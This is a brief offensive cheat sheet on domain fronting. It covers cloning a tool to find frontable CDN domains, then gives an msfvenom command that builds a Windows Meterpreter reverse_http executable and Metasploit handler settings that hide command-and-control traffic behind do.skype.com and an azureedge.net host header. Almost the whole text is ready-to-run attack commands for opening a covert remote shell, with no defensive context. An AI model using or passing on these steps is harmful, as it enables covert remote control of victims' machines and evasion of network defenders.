# Domain Fronting

It's the technique to utilize the skill manipulating the HOST in the HTTP header. We can use the CDN to setup our C2

## Find Frontable Domain

If we setup one CDN, we can use this tool to find any frontable domain. Tool [here](https://github.com/rvrsh3ll/FindFrontableDomains)

```bash
$ git clone https://github.com/rvrsh3ll/FindFrontableDomains
$ cd FindFrontableDomains/
$ sudo ./setup.sh

$ python3 FindFrontableDomains.py --domain sky.com
```

## Setup Payload

```bash
$ msfvenom -p windows/x64/meterpreter/reverse_http LHOST=do.skype.com LPORT=80 HttpHostHeader=realc2.azureedge.net -f exe > http-df.exe
```

## Setup C2

```bash
msf5 exploit(multi/handler) > set LHOST do.skype.com
msf5 exploit(multi/handler) > set OverrideLHOST do.skype.com
msf5 exploit(multi/handler) > set OverrideRequestHost true
msf5 exploit(multi/handler) > set HttpHostHeader realc2.azureedge.net
msf5 exploit(multi/handler) > run -j
```
